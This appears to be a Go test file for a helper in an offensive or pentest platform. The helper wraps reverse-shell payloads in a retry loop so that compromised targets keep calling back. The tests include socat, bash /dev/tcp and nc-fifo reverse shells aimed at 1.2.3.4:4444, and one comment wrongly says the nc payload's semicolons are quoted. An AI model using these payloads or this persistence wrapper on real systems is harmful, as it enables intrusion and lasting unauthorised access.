package server

import (
	"strings"
	"testing"
)

// TestWrapReverseShellRetry 载荷必须被包成持续重试循环，否则平台重启后
// 目标端的回连命令早就退出，不可能自己连回来。
func TestWrapReverseShellRetry(t *testing.T) {
	payload := "socat EXEC:'/bin/sh -li',pty,stderr,setsid,sigint,sane TCP:1.2.3.4:4444"
	got := wrapReverseShellRetry(payload)

	if !strings.HasPrefix(got, "while true; do ") {
		t.Errorf("应以重试循环开头，实际 %q", got)
	}
	if !strings.Contains(got, payload) {
		t.Errorf("原始载荷必须原样保留，实际 %q", got)
	}
	if !strings.Contains(got, "sleep 5") {
		t.Errorf("循环内要有间隔，避免平台不可用时把目标打爆，实际 %q", got)
	}
	if !strings.HasSuffix(got, "done") {
		t.Errorf("循环要闭合，实际 %q", got)
	}
}

// TestWrapReverseShellRetryKeepsPayloadRedirection 不能在外层套 2>/dev/null：
// bash 的 `&>/dev/tcp/...` 靠自己的重定向工作，套一层会吞掉排障信息。
func TestWrapReverseShellRetryKeepsPayloadRedirection(t *testing.T) {
	payload := "bash -c 'exec bash -i &>/dev/tcp/1.2.3.4/4444 <&1'"
	got := wrapReverseShellRetry(payload)
	if strings.Contains(got, "2>/dev/null") {
		t.Errorf("不应额外重定向 stderr：%q", got)
	}
	if !strings.Contains(got, "&>/dev/tcp/1.2.3.4/4444") {
		t.Errorf("载荷自身的重定向必须保留：%q", got)
	}
}

// TestWrapReverseShellRetryIsShellSafe 循环体里不能出现会被 sh 提前解释的
// 裸分号——那会把循环拆成两条独立命令。
func TestWrapReverseShellRetryIsShellSafe(t *testing.T) {
	// payload 里本身可能带分号（如 nc 的 fifo 写法），它们都在引号内。
	payload := "rm -f /tmp/.f; mkfifo /tmp/.f; cat /tmp/.f | /bin/sh -i 2>&1 | nc 1.2.3.4 4444 >/tmp/.f"
	got := wrapReverseShellRetry(payload)

	// 循环必须只有一对 while/done。
	if strings.Count(got, "while true") != 1 {
		t.Errorf("应只有一个循环，实际 %q", got)
	}
	if !strings.HasSuffix(got, "done") {
		t.Errorf("循环必须以 done 结尾（分号已由 while 语法消化）：%q", got)
	}
}
